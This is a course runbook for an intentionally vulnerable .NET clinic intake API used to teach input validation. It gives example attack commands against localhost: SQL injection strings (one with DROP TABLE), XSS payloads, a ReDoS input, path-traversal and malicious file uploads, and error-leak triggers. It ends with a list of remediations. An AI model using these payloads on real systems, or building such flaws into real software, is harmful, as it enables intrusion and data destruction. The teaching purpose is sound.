# Section 8: Input Validation & Injection Defense - Runbook

## Overview

This is the **Start** project for teaching input validation and injection defense in .NET 10. The project is **intentionally vulnerable** and should never be used in production.

## Project Structure

```
PulseClinic.IntakeApi/
├── src/
│   ├── PulseClinic.Api/          # Web API with vulnerable endpoints
│   └── PulseClinic.Data/         # EF Core entities and DbContext
├── tests/
│   └── PulseClinic.Api.IntegrationTests/  # Basic smoke tests
└── docs/
    └── Section8-Runbook.md       # This file
```

## How to Run

### Prerequisites

- .NET 10 SDK installed
- Any IDE (Visual Studio 2025, VS Code, Rider)

### Steps

1. **Restore dependencies:**
   ```bash
   cd PulseClinic.IntakeApi
   dotnet restore
   ```

2. **Build the solution:**
   ```bash
   dotnet build
   ```

3. **Run the API:**
   ```bash
   dotnet run --project src/PulseClinic.Api
   ```

   The API will start on:
   - HTTP: http://localhost:5000
   - HTTPS: https://localhost:5001

4. **Access Swagger UI:**
   Open your browser to: https://localhost:5001/swagger

5. **Database Location:**
   - SQLite database file: `./src/PulseClinic.Api/app_data/pulseclinic.db`
   - Migrations auto-run on startup
   - Sample data is seeded automatically

### Running Tests

```bash
dotnet test
```

## Seeded Data

The database includes sample records for testing:

- **Patients:** 3 sample patient intakes (IDs: 11111111-..., 22222222-..., 33333333-...)
- **Appointments:** 2 appointment requests
- **Staff Notes:** 3 staff notes
- **Files:** 2 uploaded file records (metadata only, no physical files)

## API Endpoints

### Intakes
- `POST /api/intakes` - Create patient intake
- `GET /api/intakes/{id}` - Get single intake
- `GET /api/intakes/search?q=...&sort=...` - Search intakes (VULNERABLE)

### Appointments
- `POST /api/appointments` - Create appointment request
- `GET /api/appointments/{id}` - Get single appointment
- `GET /api/appointments/search?q=...` - Search appointments (VULNERABLE)

### Staff Notes
- `POST /api/staffnotes` - Create staff note
- `GET /api/staffnotes/{id}` - Get staff note (JSON)
- `GET /api/staffnotes/preview/{id}` - Get staff note as HTML (VULNERABLE)
- `GET /api/staffnotes/patient/{patientIntakeId}` - List patient notes

### Files
- `POST /api/files/upload` - Upload file (VULNERABLE)
- `GET /api/files/{id}/download` - Download file (VULNERABLE)
- `GET /api/files/{id}` - Get file metadata
- `GET /api/files` - List all files

## Intentional Vulnerabilities

### 1. Missing Input Validation (Lectures 69-70)

**Problem:** DTOs lack proper validation attributes.

**Example Attack - Empty Required Fields:**
```bash
curl -X POST https://localhost:5001/api/intakes \
  -H "Content-Type: application/json" \
  -d '{
    "fullName": "",
    "email": "not-an-email",
    "dateOfBirth": "2030-01-01",
    "phone": "",
    "allergies": "",
    "symptoms": "",
    "preferredVisitDate": "2020-01-01"
  }'
```

**Expected Result:** API accepts invalid data with empty names, malformed emails, and illogical dates.

### 2. ReDoS (Regular Expression Denial of Service) - Lecture 71

**Problem:** Phone validation uses catastrophic backtracking regex without timeout.

**Example Attack:**
```bash
curl -X POST https://localhost:5001/api/intakes \
  -H "Content-Type: application/json" \
  -d '{
    "fullName": "ReDoS Test",
    "email": "test@example.com",
    "dateOfBirth": "1990-01-01",
    "phone": "+1-555-(((((((((((((((((((((((((((((((((((((((((((((((((",
    "allergies": "None",
    "symptoms": "Test",
    "preferredVisitDate": "2025-12-20"
  }'
```

**Expected Result:** Request hangs for several seconds or causes high CPU usage due to catastrophic backtracking in the phone regex.

### 3. SQL Injection (Lectures 74-75)

**Problem:** Search endpoints use raw SQL with string concatenation.

**Example Attack 1 - Search Bypass:**
```bash
# Bypass search filter to return all records
curl -X GET "https://localhost:5001/api/intakes/search?q=%27%20OR%20%271%27=%271"
```

**Example Attack 2 - Unsafe ORDER BY:**
```bash
# SQL injection via sort parameter
curl -X GET "https://localhost:5001/api/intakes/search?sort=FullName;%20DROP%20TABLE%20PatientIntakes;%20--"
```

**Expected Result:** 
- Attack 1: Returns all records regardless of search term
- Attack 2: Executes malicious SQL (may fail due to SQLite limitations, but demonstrates vulnerability)

**Safe Testing (demonstrating the vulnerability without damage):**
```bash
# Show that arbitrary SQL is executed
curl -X GET "https://localhost:5001/api/intakes/search?q=Smith%27%20UNION%20SELECT%20*%20FROM%20PatientIntakes%20WHERE%20%271%27=%271"
```

### 4. Stored/Reflected XSS (Lectures 73-74)

**Problem:** Staff note preview renders unsanitized HTML.

**Example Attack:**
```bash
# Step 1: Create a staff note with XSS payload
curl -X POST https://localhost:5001/api/staffnotes \
  -H "Content-Type: application/json" \
  -d '{
    "patientIntakeId": "11111111-1111-1111-1111-111111111111",
    "author": "Dr. XSS",
    "body": "<script>alert(\"XSS Vulnerability!\")</script><img src=x onerror=\"alert(\"XSS via img\")\"/>"
  }'

# Step 2: Note the returned ID from the response

# Step 3: Open the preview endpoint in a browser
# https://localhost:5001/api/staffnotes/preview/{id}
```

**Expected Result:** JavaScript executes in the browser, displaying alert boxes.

**Alternative XSS Payloads:**
```html
<img src=x onerror="document.body.innerHTML='<h1>HACKED</h1>'">
<iframe src="javascript:alert('XSS')"></iframe>
<svg onload="alert('XSS')">
```

### 5. Path Traversal (Lecture 78)

**Problem:** File upload uses original filename without sanitization.

**Example Attack:**
```bash
# Upload a file with path traversal in filename
# Create a test file first
echo "Malicious content" > evil.txt

# Upload with traversal path
curl -X POST https://localhost:5001/api/files/upload \
  -F "file=@evil.txt;filename=../../../evil.txt" \
  -F "patientIntakeId=11111111-1111-1111-1111-111111111111"
```

**Expected Result:** File is saved outside the intended uploads directory, potentially overwriting system files.

**Inspection:**
Check `./src/PulseClinic.Api/app_data/` and parent directories for the uploaded file.

### 6. Unrestricted File Upload (Lectures 77, 79-80)

**Problem:** No file size limits, content-type validation, or virus scanning.

**Example Attack 1 - Executable Upload:**
```bash
# Upload a suspicious executable file
curl -X POST https://localhost:5001/api/files/upload \
  -F "file=@malware.exe;filename=malware.exe" \
  -F "patientIntakeId=11111111-1111-1111-1111-111111111111"
```

**Example Attack 2 - Large File (DOS):**
```bash
# Create a large file
dd if=/dev/zero of=largefile.bin bs=1M count=1000  # 1GB file

# Upload it (will consume disk space)
curl -X POST https://localhost:5001/api/files/upload \
  -F "file=@largefile.bin" \
  -F "patientIntakeId=11111111-1111-1111-1111-111111111111"
```

**Example Attack 3 - Content-Type Mismatch:**
```bash
# Upload exe with PDF content-type
curl -X POST https://localhost:5001/api/files/upload \
  -F "file=@malware.exe;type=application/pdf;filename=document.pdf"
```

**Expected Result:** All files are accepted and can be downloaded immediately without scanning.

### 7. Error Message Leakage (Lecture 76)

**Problem:** Exception details exposed in API responses.

**Example Attack:**
```bash
# Trigger an error with malformed SQL
curl -X GET "https://localhost:5001/api/intakes/search?q=test%27%27%27%27"
```

**Expected Result:** Response includes full stack trace, connection strings, and internal implementation details.

### 8. Semantic Validation Gaps (Lecture 70)

**Problem:** Status fields accept any string value.

**Example Attack:**
```bash
curl -X POST https://localhost:5001/api/appointments \
  -H "Content-Type: application/json" \
  -d '{
    "patientIntakeId": "11111111-1111-1111-1111-111111111111",
    "reason": "Test",
    "notes": "Test",
    "status": "HackedStatus"
  }'
```

**Expected Result:** Invalid status value is accepted (should only allow "Requested", "Approved", "Rejected").

## Lecture Mapping

This project demonstrates vulnerabilities covered in these lectures:

- **Lecture 69:** All input is evil - missing validation
- **Lecture 70:** Semantic validation gaps (dates, email, status enums)
- **Lecture 71:** ReDoS (Regular Expression Denial of Service)
- **Lecture 72:** Missing length limits
- **Lecture 73:** Stored XSS via staff notes
- **Lecture 74:** SQL Injection in search endpoints
- **Lecture 75:** Dynamic ORDER BY injection
- **Lecture 76:** Error message information disclosure
- **Lecture 77:** Unrestricted file upload (size, content-type)
- **Lecture 78:** Path traversal in file operations
- **Lecture 79:** No file signature validation
- **Lecture 80:** No virus scanning or quarantine

## Remediation Preview

During the course, you'll learn to fix these vulnerabilities using:

1. **FluentValidation** or Data Annotations for input validation
2. **Regex timeouts** and safer patterns
3. **Parameterized queries** and LINQ instead of raw SQL
4. **HTML encoding** and Content Security Policy
5. **Allowlists** for ORDER BY columns
6. **File validation:** size limits, content-type allowlists, signature checks
7. **Path sanitization** and GUID filenames
8. **Proper error handling** without information disclosure
9. **Enum types** instead of free-form status strings

## Notes

- This is a teaching tool - **DO NOT deploy to production**
- All vulnerabilities are intentional and clearly marked with comments
- Each vulnerable pattern maps to specific lecture numbers
- The "Finished" project (not included here) will demonstrate proper fixes
